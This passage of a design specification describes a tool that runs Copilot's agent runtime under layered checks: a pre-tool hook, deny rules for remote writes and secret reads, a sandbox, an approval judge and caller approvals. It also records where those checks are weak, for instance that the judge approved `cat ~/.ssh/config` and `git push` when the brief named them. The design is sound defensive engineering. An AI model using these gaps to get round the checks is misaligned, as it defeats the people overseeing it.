  `stderr.log`, and runs `os.execve(cli_path, [cli_path, *sys.argv[5:]], env)`, so the flags the SDK appends are
  forwarded. `env` is `env_file` (the built env as JSON, 0600 in the call or run dir, removed afterwards; phase 4b: a
  run's file is removed once the runtime has started, not at the end of the run) plus the SDK-added names from its own
  environment, never its own environment as a whole: the shim's Python adds names at start-up (a macOS framework
  Python's `__CF_USER_TEXT_ENCODING`; PEP 538's `LC_CTYPE` when `LANG` is `C`, `POSIX` or empty; phase 2). So the
  runtime's environment is exactly `build_runtime_env`'s plus what the SDK adds (`COPILOT_HOME`,
  `COPILOT_RUNTIME_PROCESS_FILE_LOGGING`; G1, AC-C9; confirmed from the SDK source in phase 2 and checked by the
  contract test). Phase 2: the SDK tolerates the immediately closed stderr pipe (its stderr reader sees EOF and stops;
  offline and live). A decoy `lib/runtime_shim.py` in the cwd never runs (phase 2 test).
- **Client:** `CopilotClient(mode="coding-agent", runtime=..., github={"use_logged_in_user": True},
  observability={"telemetry": None})`. Never `mode="empty"`, never `for_inprocess`, never `github.token`.
- **Control channel (M12):** an inbox directory `<run_dir>/control/`. A command writes `<seq>-<request_id>.json`
  (`{v: 1, request_id, type, …}`) atomically; the supervisor polls every 0.25 s, acts, and writes one canonical
  receipt `control/done/<request_id>.json` `{request_hash, reply}` atomically (before `control/closed` at run end),
  then removes the request file. Requests are idempotent by `request_id`: a retry of a done request returns the
  stored reply, read only from that receipt (R4-07). `send` and `interrupt` accept `--request-id ID` so a caller
  whose reply timed out can retry; reusing an id with a different payload exits 3 (R2-16). `--request-id` must match
  `[A-Za-z0-9._-]{1,64}` (exit 3 otherwise). A command first looks for its receipt `control/done/<request_id>.json`,
  then for `control/closed`, so a retry after the run ended (for example after a successful `interrupt` without a
  prompt) still gets its reply (R3-15). The command waits up to 15 s; on timeout it re-checks the run state, and an
  ended run gives exit 3, a live one exit 1. At run end the supervisor (1) stops admitting requests, (2) answers
  every pending request (`{accepted: false, reason: "run ended"}` unless it was acted on) and writes all receipts,
  then (3) writes `control/closed`. A command that sees `closed` re-checks its receipt once more before it exits 3
  (R5-13). Unknown `v` → `{accepted: false, reason: "protocol"}`.
- **Between `--session` turns the supervisor exits** (`client.stop()`, release the session lock, compress the
  stream); the next turn resumes. This does not apply mid-turn: while a caller decision is pending
  (`waiting_input`, `waiting_approval`) the supervisor stays alive (A9).
- **Queue:** `send --mode enqueue` goes into a FIFO owned by the supervisor (needed for schema re-apply and
  `status`), sent with a plain `session.send` when the session goes idle. `send --mode immediate` calls
  `session.send(prompt, mode="immediate")`. A run ends when the session is idle, the FIFO is empty, and every
  accepted message has been confirmed. Phase 8 (V5, live): the main agent's `user.message` carrying the
  `messageId` that `session.send` returned confirms a message (`delivery: "steering"` when it lands in the running
  turn); `pending_messages.modified` has an empty payload and names no message. An `immediate` message that lands
  after the turn's idle runs as a turn of its own (`delivery: "idle"`) with its own idle, so the run-end rule waits
  for every message sent (ours included) to be confirmed and for an idle after that. On `stop` or `interrupt`,
  queued FIFO items are dropped and listed in `summary.control` with `dropped: true`.
- **`stop` vs `interrupt`:** `stop` is unchanged. `interrupt` calls `session.abort()`; with `--prompt-file` the
  run continues with that message, without it the run ends `aborted` / `interrupted` with the conversation saved
  (X4). Both first resolve any pending question (timeout answer) and pending approval (deny). On `stop` and
  timeout the supervisor tries `session.abort()` for at most 5 s.

### Policy mapping (specification in section 4)

- **The hook decides first and never returns `allow`.** `on_pre_tool_use` sees every call, including calls the
  CLI auto-approves (`ls`, `git log`, `gh pr view`) that never reach the permission handler (A1, A4; at `manual`
  mode on 1.0.122 none was seen in phase 4b, nor at `assisted` in phase 10). It returns
  `deny`, `None` (the call may run: either the CLI approves it or the handler sees it), or `ask` (the handler must
  decide; the runtime then sends a `kind: "hook"` request, R2). `ask` is how undecided calls that the CLI would
  auto-approve still reach review; at `auto` that request carries the judge's assessment of the model's original
  command (A5 T3).
- **The handler decides the rest** on the typed request, re-parsing `full_command_text` (shell) or `tool_args` (hook
  kind) with the same parser and the same named decision functions (§4); it never relies on the top-level
  `read_only` or on `commands[].read_only` (M2: `git -C . log` is `readOnly: false`). A handler verdict that
  contradicts the hook's is recorded as a `policy_mismatch` warning.
- **`--tools`:** `read` sets `tools.available_tools` (`READ_TOOLS` = `view`, `grep`, `rg`, `glob`, `web_fetch`,
  `web_search`: GPT models search with a built-in `rg` tool, which is treated exactly like `grep` (R6-01); the web
  tools stay at `read` (UD-1, R7-01); phase 3 derives the per-vendor names from recorded events); `auto` and `all`
  set only `tools.excluded_tools` (`skill`, agent tools with `--subagents off`, `ask_user` without `--ask`). The
  hook also denies by tool name.
- **`--allow-shell`:** valid with `read` (X1: shell is offered at `read` only when `allow_shell` is non-empty; its
  entries join the known reads, R2-05) and with `auto` (stage 0 approve). A usage error with `all`. It never matches
  an opaque or non-plain segment (R3-02, R5-01). An entry never widens the flag allowlist of a built-in rule (the
  base set, git read subcommands, the gh/aws/terraform reads), at `read` and at `auto`, including head-only entries
  such as `git`: the rule is applied to the parsed segment (§4 `known_read`, `allow_hit`; R7-04); only commands
  without a built-in rule are trusted with any flags. This also holds for entries inherited from legacy records,
  whose `allow_shell` lists `git grep` and the like (R6-03).
- **`--deny-shell`:** denied at every level and in subagents, by a parsed match or a match on the normalised raw
  command text that runs whether or not the parse succeeded (§4 `deny_hit`, `raw_hit`; R5-02, R6-04); it is best
  effort against words assembled at run time (§7).
- **`policies/read-shell.json`** (X5, R2-05): `{"tools": "read", "allow_shell": ["tf-readonly"]}`; no `add_dirs`, no
  write allowance. git read subcommands are built-in known reads; with the base set and the built-in
  gh/aws/terraform read rules they cover the rest. Until phase 11 ships it, dev and live checks pass `--policy
  read-shell --tools read`. `--policy NAME` without a slash resolves against the tool's own `policies/` directory
  through `__file__` (`--policy read-shell`); docs, memory and briefs cite only that form (M8).
- **`tf-readonly`:** kept unchanged as a known read; on PATH through the plugin's `bin/`, which `build_env`
  prepends to PATH (m6).
- **`denied`:** written by the policy at decision time, merged with `tool.execution_complete` failures whose
  `error.code` is `denied`, de-duplicated by non-empty tool call id; id-less entries stay distinct (R4-05).

### Read level (`--tools read`)

- **Sandbox, the local write barrier** (R2-02): `permissions.sandbox = SandboxConfig.from_dict({"enabled": true,
  "allowBypass": false, "allowDevToolAccess": false, "addCurrentWorkingDirectory": false, "allowTempStorage": false,
  "userPolicy": {"filesystem": {"readonlyPaths": [cwd, *add_dirs, <run inputs>, <run home>/session-state/<uuid>,
  <run home>/gitconfig, <plugin bin>, *sandbox_read_paths, *git_grants], "readwritePaths": [<run tmp>], "deniedPaths":
  [--deny-path …]}, "network": {"allowOutbound": true}, "seatbelt": {"keychainAccess": true}}})`. Every flag is
  explicit. This exact config is new: A4 and A7 ran with `allowDevToolAccess` at its default (`true`), which grants
  read access to PATH tool directories, so phase 4b checks `git log`, `gh api user`, `aws sts get-caller-identity`,
  `tf-readonly`, `rg`, `jq`, a tmp write and a repo write under it. Fallback if tools fail: add the resolved
  directories of the tools we run (`which gh aws rg jq terraform git`) to `readonlyPaths`. No `allowedHosts`: it
  works only with `allowOutbound: true` (A4 follow-up), and data out is the rules' and the caller's job.
  `GIT_CONFIG_GLOBAL` points at `<run home>/gitconfig`, which git can read inside the sandbox. It is built from an
  allowlist of the user's keys (`user.name`, `user.email`, `core.quotepath`, `core.autocrlf`, `diff.renames`,
  `log.*`, `color.ui`); `include.path`, `includeIf.*`, `core.excludesFile` and anything else are not copied
  (R3-21).
- **Platform (UD-6):** 1.0 supports macOS only. The config above is built by a per-platform builder
  (`lib/sandbox_config.py`; the `seatbelt` block only on darwin). Before any sandboxed run (`read`, and `--sandbox`
  at `auto`/`all`) the engine calls `client.rpc.sandbox.get_host_support()` (`sandbox.getHostSupport`; in the fake
  runtime and the contract test). Required capabilities: `shell` and `network`, plus `denied_paths` when
  `--deny-path` is given. The run refuses when the top-level `supported` is false or a required capability is listed
  with `supported: false`; the SDK says later runtimes may add entries and callers ignore unknown names, so a
  required entry may be absent: an absent required entry refuses (the user's decision after phase 4b recorded the
  real macOS 1.0.122 answer, which lists all five capabilities), and the upgrade checklist re-records it (R8-05). On refusal the run does not start (`failed` /
  `sandbox_unsupported`, exit 2, like the other start-up gates; R7-11) and never runs unsandboxed. `auto` and `all`
  without `--sandbox` do not depend on the sandbox. On an unsupported platform the launcher and `doctor` say so
  plainly. Linux is a later milestone (§8).
- **`sandbox_read_paths` (UD-7):** user config (§1 Packaging), default `["~/.config/gh", "~/.aws"]`, replacing the
  hard-coded list. Each entry is `~`-expanded, then its realpath is used (in the sandbox, `doctor` and the summary),
  deduplicated (R7-02). A missing default entry is skipped silently; a missing user-configured entry is skipped with
  a warning (`doctor`, summary); so is an entry whose realpath is not a directory (R8-09). A hard config error
  (`doctor` problem; `read` exits 3) only for a relative entry, or a realpath equal to `/`, to `realpath(HOME)` or
  to an ancestor of `HOME`, so a user without `~/.aws` or `~/.config/gh` can still run `read`. It only widens what
  the sandbox can read; it never changes the rules or the `in_roots` roots, so `cat ~/.aws/config` still goes to the
  caller. `doctor` and the summary (`sandbox_read_paths`) show the effective list. A kubectl user adds `~/.kube`
  (UD-5).
- **Git grants (R6-02, option C):** before the run, on the host (outside the sandbox, with the git location
  variables stripped as `GIT_LOCATION_VARS` does today, plus the `GIT_CONFIG_COUNT` hardening), `prepare_run` runs
  `git rev-parse --path-format=absolute --show-toplevel --git-dir --git-common-dir` for the effective cwd (the
  `--isolate` copy when isolated) and each `add_dir`, and follows `objects/info/alternates` recursively: relative
  entries resolve against that `objects/` directory, blank and `#` lines are skipped, and a visited set stops
  cycles (R7-06). A grant whose realpath is `/`, `HOME` or an ancestor of `HOME` is skipped with a warning (the
  dotfiles-repository case). The realpaths outside the existing read
  roots are added to `readonlyPaths` only, never to the `in_roots` roots, so git works in linked worktrees, from a
  subdirectory, in submodules, with alternates and separate git dirs, while a direct `cat ../x/.git/config` still
  goes to the caller. They are recorded in `run.json`, the summary (`sandbox_git_grants`) and `doctor` (for its
  cwd).
- **Accepted caveat:** `keychainAccess: true` opens the keychain to every sandboxed command, not only gh. It is
  needed for gh's keyring login (A7).
- **Identity:** the machine's existing gh keyring login, and the caller's AWS profile through `--env
  AWS_PROFILE`. No token masking, no `credentials.envVars`, no proxy CA, no token shim, no PAT.
- **AWS SSO refresh (open item from A7):** a refresh writes `~/.aws/sso/cache`, which stays read-only. Decision:
  SKILL.md tells the caller to run `aws sso login` before a read run that needs AWS; inside the run an expired
  token fails with an auth error that the model reports. Phase 4b: `aws` fails fast with "Token has expired and
  refresh failed" (exit 255), which is clear; no `doctor --aws-profile` check is needed.
- **No write tools** (`create`, `edit`, `apply_patch` are not offered and are denied by name). Write requests are
  rejected.
- **Rules fast path** (§4): known reads approved (plain, non-opaque segments only; R5-01); known remote writes (gh,
  aws, terraform, `git push`, publish …, parsed from `full_command_text`, subcommand-aware, every segment of a
  compound command separately, A6/A8) denied. Because the sandbox handles local writes, the rules decide only remote
  effects, data sent out and secret reads (A5).
- **Everything else** goes to the caller (`waiting_approval`). No Copilot judge, no classifier.
- **Handoff (U1):** the model writes nothing outside the run's tmp and the session's own state directory (the
  post-run snapshot writes git objects as today). The handoff is the final answer (`answer.md`, plus `structured`
  with `--schema`); the caller writes any file.
- **Brief line (R2-13, R3-21):** at `read`, and only when shell is offered (X9), the brief starts with "You may read
  with gh, aws and terraform. Do not push, publish, deploy, comment or change anything remote; leave that to the
  caller."

### Auto level (`--tools auto`)

- **Stage 0, rules:** `decide_shell_auto` (§4), used by the hook and by the handler alike (R3-03): `--deny-shell`
  match or `self_control` → deny; the command is decidable (plain words) and every segment matches `--allow-shell`,
  is not opaque and has no output redirect other than `/dev/null` or an fd duplication (R2-03) → approve; else the
  judge. Nothing else; no outward denies.
- **Stage 1, Copilot judge:** `permissions.mode = "assisted"` (A1). The verdict arrives as an optional
  `assisted_approval_assessment` in the handler's invocation (`judge_verdict`, §4). Only `completed` + `approve` →
  approve.
- **Stage 2, the caller:** anything else (`completed` + `requireApproval`, `excluded`, `failed`, `not-run`,
  `unavailable`, or no assessment; R3-07) → the run goes to `waiting_approval`; the pending record holds the tool,
  arguments, the judge's status and rationale.
- **Stage 3, the user:** the caller asks the user when it cannot decide, then answers. No answer by our deadline →
  deny with feedback.
- **Auto-approved calls:** the hook returns `ask` for every shell call not decided at stage 0, so calls the CLI
  would auto-approve still produce a `kind: "hook"` request with a judge assessment of the original command (A5
  T3). Tools on the "typed request follows" list (§4 hook rows 3, 4 and 7: `view`, `grep`, `rg`, `glob`, `create`,
  `edit`, `apply_patch`, `web_fetch`, `web_search`, `task` and agent tools, `read_bash`, `stop_bash`, `list_bash`,
  `ask_user` with `--ask`) return `None`; where the policy depends on a handler decision, the runtime's typed
  request brings it there. Documented exceptions: `task` (hook plus child requests only) and reads in `--add-dir`
  directories (pre-granted, R4-10) (R6-15). `write_bash`
  has its own row (6: raw deny checks, then the judge; R5-08); any other tool returns `ask` (row 8, R2-10).
- **`--add-dir` at `auto` (R4-10):** the runtime pre-grants `filesystem.additional_directories`, so a read inside
  them may run without a typed request and so without a judge assessment. These are directories the caller granted;
  the judge is not a boundary. **Verify in phase 9** whether such a read produces a request.
- **Judge model and cost:** the runtime's default judge model (the SDK documents `gpt-5.5` for Copilot accounts);
  not set by us. Whether judge calls are billed is not visible in `get_metrics()` (A1); **verify in phase 9**.
- **Accepted trade-off:** the judge treats the brief as the human's authority. It approves what the brief names
  (A1: `git push origin main`; A3: `cat ~/.ssh/config`), and nothing re-checks it. The judge is probabilistic and
  "not a security boundary" (CLI help). The API is experimental and tied to the pinned CLI; a CLI upgrade must
  re-run A1 (upgrade checklist).

### All level (`--tools all`)

Everything runs: every tool, outward actions, and every permission kind the pinned SDK decodes (shell, write,
read, url, mcp, memory, custom-tool, hook, extension-management, extension-launch, extension-env-access,
workflow). The SDK raises on an unknown kind before the handler runs, so a new kind is an upgrade-checklist item
(R2-21). Only `--deny-shell` applies, plus the always-applied exclusions (`skill`, agent tools with `--subagents
off`, `ask_user` without `--ask`). The `self_control` deny of §4 does not apply at `all` (UD-3): there are no
approvals to forge, `all` is really all, and a delegate at `all` may legitimately drive other runs. read < auto <
all. `--sandbox` remains the boundary for untrusted input.

### Caller decisions: `ask_user` and approvals (M13)

- **States:** `ACTIVE = (starting, running, waiting_input, waiting_approval)` (the run is alive: `stop`, `settle`,
  `gc` and the session lock treat it as running). `WAITABLE = (starting, running)`: `wait_for` loops only on these.
- **How the caller learns:** `wait`, `run --wait` and `result` return at once with exit 124 and `state:
  "waiting_input"` plus `question: {id, text, choices, allow_freeform, deadline}`, or `state: "waiting_approval"`
  plus `approvals: [{id, tool_call_id, tool, target, command, detail: {intention, diff (first 4 KB), url,
  tool_args}, agent_id, stage, rule_reason, judge: {status, recommendation, rationale} | null, deadline}]`. `status`
  shows the same with exit 0 (R2-15, R2-22).
- **Both kinds pending (R7-12):** with subagents a question and approvals can be pending at once. The waiting
  snapshot always carries both `question` and `approvals`, plus `pending_kinds`; the state is `waiting_approval` if
  any approval is pending, else `waiting_input`, recomputed after every resolution.
- **Publication (R2-17, R3-21):** the change to and from a waiting state, and each pending add or removal, is
  written atomically to `<run_dir>/waiting.json` at once (`current_state()` reads it; it is in `RUN_DROPPED`),
  before the handler blocks, bypassing the `progress.json` throttle. A resolution is recorded before its
  receipt `control/done/<request_id>.json` is written (R4-07).
- **ask_user:** off by default; `--ask` turns it on (policy `ask: true`), adds `ask_user` to `available_tools` at
  `read` and leaves it out of `excluded_tools` at `auto`/`all`. The handler records the question and waits for
  `answer` up to `--ask-timeout` (default 300 s, never past the deadline minus 60 s). On timeout it answers
  `{"answer": "No answer from the caller. Decide yourself, state the assumption in your final answer, and do not
  ask again.", "wasFreeform": True}` and adds a warning; after one timeout or five questions, later questions get
  that answer at once. **Verify in phase 9** (V12) whether a freeform answer to a choice-only question is accepted;
  if not, `answer --text` on a choice-only question exits 3, and phase 9 defines a timeout resolution for such a
  question that does not pick a choice for the caller (for example, failing the request with the fallback text as
  its error) before AC-B4 is signed off (R2-22).
- **Approvals:** a pending decision is an awaited future in the permission handler (handlers run as asyncio
  tasks; no threading lock is held across an await; `status` and `stop` stay responsive, R2-25). Its timeout is ours
  alone: the runtime waits at least 40 min on a handler and 15 min on a hook, and applies a late answer (A9).
  - One decision per call (R2-09, R3-06): decisions are keyed by a non-empty `tool_call_id` (the field is
    optional in the SDK); an id-less request is decided on its own. A later request reuses an earlier verdict only
    with the same non-empty id, the same operation class (`shell`, `read-path`, `write-path`) and the same
    normalised target, after re-checking `deny_hit`, `self_control` (at `read` and `auto`) and the sandbox-bypass
    flags (§4 handler, R4-05, R5-11); otherwise it is decided afresh. So for a hook request followed by its typed
    request the caller is asked once and one timeout runs. Phase 4b: the runtime sends `toolCallId` on the hook and
    on each request, and one shell call can raise two requests with the same id (§5 Phase 4b outcomes); the keying
    is built and tested in phase 9.
  - `--approval-timeout S` (policy `approval_timeout`, default 600 s), never past the run deadline minus 60 s;
    with less than 60 s left the call is denied at once. The wait counts against `--timeout`.
  - Ids: each pending approval gets an id (`a1`, `a2`, … per run). Several may be pending at once (parallel tool
    calls, subagents). `approve` requires `--id`, so it never lands on a newer call than the one the caller saw;
    `deny` without `--id` denies the only pending one and exits 3 when there are several (R2-15).
  - Atomic: the first of {caller answer, timeout, `stop`, `interrupt`, run deadline} resolves the approval under
    the policy lock; the others see it resolved. Under the lock, a caller answer first compares the wall clock with
    the approval's deadline: if it has passed (for example after sleep, before the timer ran), the approval
    resolves as timeout and the answer exits 3 (R5-12). A late or duplicate answer exits 3 with `{"error": "approval
    already resolved", "resolution": "timeout"|…}`.
  - Timeout → reject with feedback "No approval from the caller within N s, so this call was denied. Do not retry
    it; continue without it or explain in your final answer." Every pending call waits its own timeout; there is
    no short-circuit after earlier timeouts (UD-2).
  - `stop` while waiting: deny pending approvals ("run stopped"), abort the session, then the normal stop.
  - `send` while waiting: accepted; the model sees it after the pending call is resolved.
- **Logging:** every rule, judge, caller, timeout and stop decision is one `copilot_delegate.decision` record and
  one entry in the summary's `auto_decisions` `[{tool_call_id, tool, target, stage: rule|judge|caller|timeout|stop,
  verdict: approve|deny, reason, judge}]` (at `read` and `auto`). Denials also appear in `denied`.

### What replaces JSONL parsing

The supervisor's recorder is a raw `session.event` tap installed after `client.start()` and before
`create_session`/`resume_session`, so creation events (`session.start`, `session.info`, `remote_steerable_changed`)
are recorded (M10). It writes every non-delta event as one line of `<run_dir>/events.jsonl` (X2), taken from the
wire before the SDK parses it (V7: `event.to_dict()` is lossy and `get_raw_events()` lacks the ephemeral events;
§5 "Phase 4a outcomes"), plus its own `copilot_delegate.*` records
(decisions, usage samples, control commands, questions, approvals, follow-up marker, engine errors, warnings,
the permission mode applied on create and resume).
Resumed history is not replayed into the answer (phase 5 test). `finalize` stays file-driven, so `settle` can
still write a summary after a lost supervisor. `lib/sdk_events.py` holds `analyse_sdk(events)` and
`decide_state_sdk(...)`.

| Summary field | Source under the SDK engine |
|---|---|
| `messages_file`, `answer_file` | `assistant.message` without `agentId` (`data.content`); the answer is the messages after the last main-agent `tool.execution_start` / `_complete` of the last turn (same rule as `analyse`) |
| `models_used`, `model_fallback` | `data.model` of main-agent `assistant.message` and `assistant.usage`; `session.model_change` adds a warning |
| `tool_calls`, `commands` | `tool.execution_start` (`toolName`, `arguments`) and `tool.execution_complete` (`success`, `shellExecution.exitCode`); unfinished `bash` → `ran: null` |
| `denied`, `auto_decisions` | `copilot_delegate.decision` records + `tool.execution_complete` with `error.code == "denied"` |
| `subagents` | `subagent.started` (`agentName`, `model`, `modelSelectionSource`), `subagent.completed` (`totalToolCalls`), `subagent.failed`, keyed by `toolCallId` |
| `disabled_tools` | `session.info` "Disabled tools: …" (emitted by 1.0.122, phase 4b), else the names removed by the level |
| `premium_requests` | `session.rpc.usage.get_metrics().total_premium_request_cost`, sampled after create/resume (baseline), at every `session.idle`, before a follow-up and before abort; each sample is appended to `events.jsonl`. The run's value is the high-water mark (the maximum valid sample) minus the baseline. It is `0` when the run provably ended before any `session.send` (gates, invalid model or effort), and `null` with a warning when work happened but was not measured, including a missing baseline after create/resume (M11, R2-20, R3-19). Phase 5: the metric is the conversation's total, restored on resume (a resumed baseline is the earlier runs' total), so the delta is each run's own; the follow-up adds to the same session's total. Subagent calls add none of their own (initiator `sub-agent`; §5 Phase 5 outcomes) |
| "has a result" | a non-aborted `session.idle` after the last accepted message |
| `aborted` | `session.idle` with `aborted: true`, or an `abort` event; `stop` and timeout come from the supervisor's flags |
| `invalid_request` (exit 3) | model not in `client.list_models()` (checked before `create_session`; skipped with a warning if the list call fails); `create_session` raising the unsupported-effort JSON-RPC error; `session.error` with `errorType: "query"` whose message matches `Model "…" is not available` (arrives before any model call; G7; any other `session.error` is `copilot_error`) |
| `content_filtered` | the last main-agent `assistant.usage` after the last user message has `contentFilterTriggered` (the final answer's own call, phase 4b), or the answer starts with `CONTENT_FILTER` |
| `no_answer` | unchanged rule: empty answer and no changed files |
| `schema_mismatch` | final answer not JSON, or not matching `--schema` (answer kept) |
| `copilot_error` | any other `session.error`, the runtime exiting or the connection failing before idle, or no idle |
| `error` | `session.error` messages + the tail of `stderr.log` |
| `followup` | `FOLLOWUP_PROMPT` sent on the same live session; marker and rules (`wants_followup`, 60 s minimum) unchanged |
| `session_uuid` | `create_session(session_id=uuid)`; the engine fails the run if `session.session_id` differs, so `foreign_sessions` applies to CLI-engine runs only |
| session adoption (`finish_session`) | existence of `home/session-state/<uuid>/events.jsonl` (phase 5: the runtime makes the directory at create and writes `events.jsonl` only at the first send; resuming before that fails with "Session not found") |

`events.jsonl` is compressed to `events.jsonl.xz` at run end. Streaming deltas go only to `progress.json`.

### Tests

- **`tests/fake_runtime.py` replaces `fake_copilot.py`:** a stdlib JSON-RPC stdio server (Content-Length framing)
  started through the shim (`COPILOT_DELEGATE_RUNTIME`). It answers `connect`, `ping`, `status.get`,
  `auth.getStatus`, `models.list`, `session.create`, `session.resume`, `session.send`, `session.abort`,
  `session.detach`, `session.options.update` (the SDK sends `git.coauthor_enabled` and `skip_custom_instructions`
  that way after create and resume; recorded, and listed in the contract test, R3-12), `sandbox.getHostSupport`
  (R7-11), the usage, permission-mode
  and pending-request methods, and plays a scenario file: emit
  events, call `hooks.invoke` (`preToolUse`) and perform a side effect only when not denied, raise
  `permission.requested` (with or without an `assisted_approval_assessment`, and `kind: "hook"` after a hook
  `ask`), send `userInput.request`, sleep, crash, hang (at handshake, auth, send, metrics and detach; M9), spawn
  grandchildren, write files.
- **Not the SDK's replay proxy:** it needs the real CLI, a Node harness and a fake `github.token` (the code path
  this tool must never take), and cannot produce the crash, hang and leftover-process cases.
- **Auto-approval pair (G3, AC-C6):** every policy scenario whose decision depends on the handler (R6-15, R7-20)
  runs as "hook only" (the runtime approves by itself) and "hook + permission request", and must give identical
  outcomes; for `task` and `--add-dir` reads the expected coverage is asserted instead. Extra scenarios: "hook
  raises", "hook unanswered" (M2), "hook `ask` → hook request → typed request" for the same call (R2-09), two
  id-less requests with opposite outcomes (R3-06), and a redirected `--allow-shell` command routed through `ask` to
  a `kind: "hook"` request with `requireApproval`, which waits and does not run (R3-03).
- **Offline suite (G6, AC-H1):** `python3 -m unittest discover -s tests` with `HOME` set to an empty temp
  directory, no tokens, and a guard that fails any test opening a non-loopback socket. SDK-dependent tests run in
  the engine venv; CI builds it from the lock, so they are never skipped in CI.
- **Keeping the fake honest:** scenarios derived from `events.jsonl` captured by the live smoke
  (`tests/fixtures/sdk/`, regenerated against the fake for publication); `tests/test_sdk_contract.py` checks every
  wire method and SDK attribute we use against the installed SDK, including that the keys passed to
  `create_session` and `resume_session` are each a subset of that call's signature (create-only subtypes of
  `filesystem` and `instructions` included; R2-01).
- **Per-vendor tool shapes (M18):** phase 3 builds fixtures from existing GPT and Gemini tool calls (`apply_patch`
  for GPT; synthetic copies in the repository) so target extraction for `denied` and `auto_decisions` covers every
  family; phase 11 runs one live `auto` run per vendor family, each performing one native write (`apply_patch` for
  GPT; R2-24).
- **Shared lifecycle tests:** `tests/helpers.py` `Env` gets an engine switch; engine-neutral bodies run for both
  engines until phase 13.
- **Live smoke:** `tests/live/smoke.py --phase N | --all`, model `claude-haiku-4.5` unless a check names a
  family, scratch repository, dev state, config and engine overrides. Policy checks pass only with an observed
  attempted call (a hook or permission record for that call) plus a side-effect sentinel; a model that declines
  to try is a failed check, not a pass (M19). A check that fails twice is fixed against the fake first.

### Fail-closed account check

- The expected account is `{host, login}` in the user config. No config and no login to record → exit 3 with the
  fix.
- After `client.start()` and before any session: `await client.get_auth_status()` must have `is_authenticated is
  True`, `auth_type == "user"`, and `host` and `login` equal to the expected ones (login case-insensitive). Any
  other result, or an exception, stops the client and ends the run `failed` / `account_mismatch` (exit 2) with
  zero premium requests. `models` and `doctor` apply the same check.
- **Token variables (A6 finding 1):** `GH_TOKEN`, `GITHUB_TOKEN`, `COPILOT_GITHUB_TOKEN` and
  `COPILOT_SDK_AUTH_TOKEN` replace Copilot's stored login, so none may reach the runtime. The runtime env is
  `build_env`'s cleared set (`HOME`, `USER`, `PATH`, `LANG`, `TERM`, `TMPDIR`, `COPILOT_HOME`,
  `NODE_DISABLE_COMPILE_CACHE=1`, `AWS_PAGER=`, `GH_PAGER=cat`, `PAGER=cat`, `GH_PROMPT_DISABLED=1`,
  `GH_NO_UPDATE_NOTIFIER=1` (R3-14), `COPILOT_BASH_PATH=/bin/bash` (R6-16), `COPILOT_DISABLE_LOGIN_SHELL_ENV=1` (the
  runtime otherwise captures a login-shell environment for tool commands, whose profile could export a token or
  change PATH; R5-03), the run marker, read-level git variables) plus the names the caller passes with `--env` or
  policy `env` (for example `AWS_PROFILE`, `AWS_REGION`), taken from the caller's environment, plus what the SDK
  adds. `PATH` is the caller's minus relative entries and entries inside the read roots or the run's tmp (R6-11).
  `CDPATH` is never passed (the tracked `cd` prefix in §4 assumes plain `cd`; R7-03, R8-01), and `--env`/`env`
  naming `CDPATH`, `BASH_ENV` or `ENV` exits 3 (non-interactive bash sources `$BASH_ENV`; R8-14).
  `--env`/`env` names starting with `COPILOT_` or `GITHUB_COPILOT_` (for example `COPILOT_ALLOW_ALL`,
  `GITHUB_COPILOT_API_TOKEN`) exit 3, except the ones we set ourselves (R6-17). Checks: (1) `--env`/`env` naming any
  of the four → exit 3 at option resolution; (2) the engine asserts the final dict handed to `for_spawned_stdio`
  (and the env the SDK will add) contains none, else `failed` / `account_mismatch` before spawn; (3) `doctor` runs
  the same assertion on the env it would build, and reports, as information, which of the four are set in the
  caller's shell (they are not passed on). `use_logged_in_user=True` is always explicit. The summary records
  `account`.

## 2. Binding rules: the installed skill keeps working

The skill at `~/.claude/skills/copilot` is used by other sessions and agents until the cutover in phase 12. Every
phase before it obeys these rules; a change that cannot is redesigned.

1. **No changes to the installed skill.** Work happens in a separate checkout (for example
   `~/code/november-skills/`). Nothing under `~/.claude/skills/copilot/` changes before cutover. The planning docs
   there are copied, scrubbed (§1 First commit), into the repository in phase 0.
2. **Separate state, enforced in code (B1).** Every dev, test and live command sets
   `COPILOT_DELEGATE_STATE=~/.cache/copilot-delegate-dev` (tests: temp directories), and `COPILOT_DELEGATE_CONFIG`
   and `COPILOT_DELEGATE_ENGINE_DIR` to scratch paths; so does every `CLAUDE_CONFIG_DIR` scratch check. From phase
   0 the new code refuses (exit 1, `kind: "state"`) a pre-existing state directory that holds runs but no adoption
   marker `state-adopted.json`; cutover writes it with `doctor --adopt-state`. When the new code finds the state
   directory absent or without runs, it writes the marker itself, atomically under the gc lock, before creating
   anything (R2-08). Tests: the refusal, and two commands on a fresh state. The engine cache
   `~/.cache/copilot-delegate/engine/` may be created early: the installed `gc` does not touch it.
3. **No user-scope plugin install before cutover.** Plugin behaviour is tested with `claude -p --plugin-dir
   <checkout>/plugins/copilot`; marketplace install and update flows with `CLAUDE_CONFIG_DIR=<scratch>` plus the
   rule 2 overrides.
4. **No PATH collisions.** The installed skill is called by full path, and `~/.local/bin/tf-readonly` stays.
5. **Live checks** use scratch repositories and the dev state directory only.
6. **Rehearsal before cutover (M15, M16),** by the method of the 2026-11-01 plan: copy only settled runs and
   sessions into a throwaway root, rewrite every absolute path in the records into that root, point repository paths
   at non-existent targets, set `COPILOT_DELEGATE_BIN=/usr/bin/false` for the CLI side, and resume live only a fresh
   scratch conversation. The copy includes a v1 `tools: edit` record (R2-07). The copy has runs but no adoption
   marker, so the release candidate first must refuse it (rule 2); then `doctor --adopt-state` runs with the
   throwaway state override (R4-08). Real-state adoption stays in phase 12. On the copy, the release candidate
   runs `status`, `result`, `settle`, `gc`, `resume` and `run --session`; then the installed old skill, with the
   state override pointing at the copy (R3-20), runs `status`, `result` and `gc` on records after SDK turns, and
   resumes the fresh scratch conversation after an SDK turn with the real old CLI (V6, R2-27; only the copied
   records use `/usr/bin/false`). The changelog notes what does not survive.
7. **Reversible cutover (phase 12), in this order (M17):**
   1. Check every run dir in the real state (not `status`): non-blocking `flock` on each run and session lock,
      and no live `supervisor.json` pid. Any active run → wait.
   2. Copy `~/.claude/skills/copilot` to `~/.cache/copilot-delegate/skill-backup-<date>`; back up
      `~/.claude/settings.json` and the memory files that cite the old skill paths or flags (find them with grep;
      the owner had 9, in two projects).
   3. Install the plugin in the user scope with auto-update on.
   4. Move the old skill directory away; remove the `~/.local/bin/tf-readonly` symlink. Repeat step 1; a run
      started in between → roll back.
   5. `COPILOT_DELEGATE_STATE=~/.cache/copilot-delegate copilot-delegate doctor --adopt-state` (adoption refuses
      without an explicit `COPILOT_DELEGATE_STATE`); check that `/copilot` resolves to the plugin and reads the
      existing runs and sessions.
   6. Update those memory files to `copilot-delegate` and `--policy read-shell`.
